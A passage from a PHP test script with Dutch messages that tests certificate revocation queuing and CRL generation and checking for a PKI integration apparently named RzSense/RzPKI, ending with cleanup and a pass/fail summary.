ok(count($rvCalls) === 1 && count(PkiRevoke::queue()) === 1 && (int) setting('pki_revoke_pause', '0') > time() && setting('pki_revoke_err', '') !== '',
    'intrekken: token zonder het recht, de wachtrij wacht een uur (met de fout op de kaart)');
save_setting('pki_revoke_pause', '0');
$rvCode = 404;
PkiRevoke::cron();
ok(PkiRevoke::queue() === [] && (json_decode((string) setting('pki_revoke_log', ''), true)[0]['st'] ?? '') === 'skip', 'intrekken: niet gevonden in RzPKI, overgeslagen');
$rvCode = 200;
// een agent krijgt een nieuw clientcertificaat: het vorige pas intrekken als hij het nieuwe gebruikt
$rvCalls = [];
$bKey = $pkKey();
openssl_csr_export(openssl_csr_new(['commonName' => 'rzsense-agent-' . $pkId], $bKey, ['config' => $pkCnf, 'digest_alg' => 'sha256']), $bCsr);
$bCert = $pkSign($bCsr, $interPem, $iKey, 'cli');
$rvOldSerial = (string) ((AgentData::get($pkId, 'pki_cert') ?? [])['issued']['serial'] ?? '');
Pki::agentResult($pkId, ['code' => 200, 'data' => ['status' => 'issued', 'certificate' => $bCert, 'chain' => $interPem], 'error' => ''], Pki::pin($bCsr));
$rvQ = PkiRevoke::queue();
ok($rvOldSerial !== '' && count($rvQ) === 1 && $rvQ[0]['serial'] === PkiRevoke::serial($rvOldSerial) && $rvQ[0]['wait_fp'] === Pki::fp($bCert),
    'agent vernieuwd: het vorige clientcertificaat staat klaar om in te trekken');
AgentData::put($pkId, 'pki', ['have' => 'iets anders']);
PkiRevoke::cron();
$rvWait = $rvCalls === [];
AgentData::put($pkId, 'pki', ['have' => Pki::fp($bCert)]);
PkiRevoke::cron();
ok($rvWait && count($rvCalls) === 1 && PkiRevoke::queue() === [], 'agent vernieuwd: pas intrekken als de agent het nieuwe gebruikt');
// server verwijderd: zijn clientcertificaten (reden 5)
PkiRevoke::hostDeleted($pkId, 'ci');
$rvQ = PkiRevoke::queue();
ok(count($rvQ) >= 1 && in_array(PkiRevoke::serialOf($bCert), array_column($rvQ, 'serial'), true) && array_unique(array_column($rvQ, 'reason')) === [5],
    'server verwijderd: zijn clientcertificaten gaan in de wachtrij (niet meer in gebruik)');
save_setting('pki_revoke_q', '');
// servercertificaat verwijderd: alleen wat RzSense zelf bij RzPKI aanvroeg, over 24 uur
$pkS = Pki::state();
$pkS['server'] = ['serials' => ['99901' => 'ff06']];
save_setting('pki_state', (string) json_encode($pkS));
PkiRevoke::certDeleted(99901, ['created_by' => 'ci', 'label' => 'RzPKI x', 'not_after' => date('Y-m-d H:i:s', time() + 86400)]);
$rvNone = PkiRevoke::queue() === [];
PkiRevoke::certDeleted(99901, ['created_by' => 'RzPKI', 'label' => 'RzPKI x', 'not_after' => date('Y-m-d H:i:s', time() + 86400), 'pin' => 'P']);
$rvQ = PkiRevoke::queue();
ok($rvNone && count($rvQ) === 1 && $rvQ[0]['serial'] === 'ff06' && (int) $rvQ[0]['nb'] >= time() + PkiRevoke::WAIT - 5 && $rvQ[0]['pin'] === 'P',
    'servercertificaat verwijderd: alleen dat van RzPKI, en pas over 24 uur');
save_setting('pki_revoke_q', '');
save_setting('pki_revoke', '0');
// De CRL: met openssl ondertekend door het tussencertificaat en de root, en zoals nginx hem gebruikt (hele keten)
$crlDir = sys_get_temp_dir() . '/rzcrl-ci-' . bin2hex(random_bytes(4));
mkdir($crlDir);
$crlMake = static function (string $name, string $caPem, $caKey, array $revoked, bool $idp = false) use ($crlDir): string {
    $d = "$crlDir/$name";
    mkdir($d);
    file_put_contents("$d/ca.pem", $caPem);
    openssl_pkey_export($caKey, $k);
    file_put_contents("$d/ca.key", $k);
    $idx = '';
    foreach ($revoked as $sn) {
        $sn = strtoupper($sn);
        $idx .= "R\t301231000000Z\t" . gmdate('ymdHis') . "Z\t" . (strlen($sn) % 2 ? "0$sn" : $sn) . "\tunknown\t/CN=x\n";
    }
    file_put_contents("$d/index.txt", $idx);
    file_put_contents("$d/crlnumber", "01\n");
    file_put_contents("$d/ca.cnf", "[ca]\ndefault_ca = c\n[c]\ndatabase = $d/index.txt\ncrlnumber = $d/crlnumber\ndefault_md = sha256\ndefault_crl_days = 1\n"
        . "certificate = $d/ca.pem\nprivate_key = $d/ca.key\n"
        // zoals step-ca: een Issuing Distribution Point met een ander adres dan in de certificaten (1.425.1)
        . ($idp ? "crl_extensions = ext\n[ext]\nissuingDistributionPoint = critical, @idp\n[idp]\nfullname = URI:https://ca.voorbeeld:9000/1.0/crl\n" : ''));
    exec('openssl ca -gencrl -batch -config ' . escapeshellarg("$d/ca.cnf") . ' -out ' . escapeshellarg("$d/crl.pem") . ' 2>&1', $o, $rc);
    return $rc === 0 ? (string) file_get_contents("$d/crl.pem") : '';
};
$crlBad = $pkSign(openssl_csr_new(['commonName' => 'ci-ingetrokken'], $pkKey(), ['config' => $pkCnf, 'digest_alg' => 'sha256']), $interPem, $iKey, 'cli');
$crlGood = $pkSign(openssl_csr_new(['commonName' => 'ci-goed'], $pkKey(), ['config' => $pkCnf, 'digest_alg' => 'sha256']), $interPem, $iKey, 'cli');
$crlIca = $crlMake('ica', $interPem, $iKey, [PkiRevoke::serialOf($crlBad)], true);
$crlRoot = $crlMake('root', $rootPem, $rKey, []);
$crlDer = base64_decode((string) preg_replace('/-----[A-Z0-9 ]+-----|\s/', '', $crlIca));
$chk = PkiRevoke::checkCrl($crlDer, $rootPem . "\n" . $interPem);
$chkBad = PkiRevoke::checkCrl($crlDer, $rootPem);
ok($crlIca !== '' && ($chk['serials'] ?? []) === [PkiRevoke::serialOf($crlBad)] && ($chk['next'] ?? 0) > time() + 3600 && isset($chkBad['error']),
    'CRL (met Issuing Distribution Point, zoals step-ca): DER omgezet, ondertekend door RzPKI, geldig tot, ingetrokken serienummer, en een andere CA geweigerd');
$GLOBALS['pki_crl_fake'] = static fn(string $path): array => ['code' => 200, 'error' => '', 'body' => $path === '/crl/ica.crl' ? $crlDer : $crlRoot];
$crlAll = PkiRevoke::fetchCrl();
ok(($crlAll['serials'] ?? null) === [PkiRevoke::serialOf($crlBad)], 'CRL: tussencertificaat en root samen');
save_setting('pki_crl', '');
$hashNo = Pki::webHash();
PkiRevoke::crlCron();
$crlI = PkiRevoke::crlInfo();
ok(PkiRevoke::isRevoked(PkiRevoke::serialOf($crlBad)) && !PkiRevoke::isRevoked(PkiRevoke::serialOf($crlGood)) && Pki::webHash() === $hashNo && ($crlI['count'] ?? 0) === 1,
    'CRL: RzSense kent de ingetrokken serienummers zelf; de webserver krijgt de CRL niet (een CRL met ander bereik weigerde alle agents)');
$GLOBALS['pki_crl_fake'] = static fn(string $path): array => ['code' => 200, 'error' => '', 'body' => $path === '/crl/ica.crl' ? $crlDer : 'rommel'];
ok(isset(PkiRevoke::fetchCrl()['error']), 'CRL: kapotte CRL van de root, niet gebruiken');
unset($GLOBALS['pki_crl_fake']);
ok(!str_contains((string) Pki::apacheBlock($ap, '/b.pem'), 'Revocation'), 'Apache: geen CRL in de webserver');
foreach (array_merge(glob("$crlDir/*/*") ?: [], glob("$crlDir/*.pem") ?: []) as $f) {
    @unlink($f);
}
foreach (glob("$crlDir/*", GLOB_ONLYDIR) ?: [] as $f) {
    @rmdir($f);
}
@rmdir($crlDir);
if ($pkRow) {
    Certs::delete((int) $pkRow['id'], 'ci');
}
save_setting('cert_agents', (string) $pkAgentsOld);
unset($GLOBALS['sm_config']['certs_dir'], $GLOBALS['sm_config']['pki_dir']);
@unlink("$pkDir/pki/server.key");
@rmdir("$pkDir/pki");
@rmdir("$pkDir/certs");
@rmdir($pkDir);
unset($GLOBALS['pki_api_fake']);
q('DELETE FROM agent_data WHERE host_id = ?', [$pkId]);
q('DELETE FROM hosts WHERE id = ?', [$pkId]);
foreach ($pkOld as $k => $v) {
    if ($v === null) {
        q('DELETE FROM settings WHERE name = ?', [$k]);
    } else {
        save_setting($k, (string) $v);
    }
}
@unlink($pkCnf);

echo "\n" . ($fails ? "✘ $fails van $n mislukt\n" : "✔ alle $n tests geslaagd\n");
exit($fails ? 1 : 0);
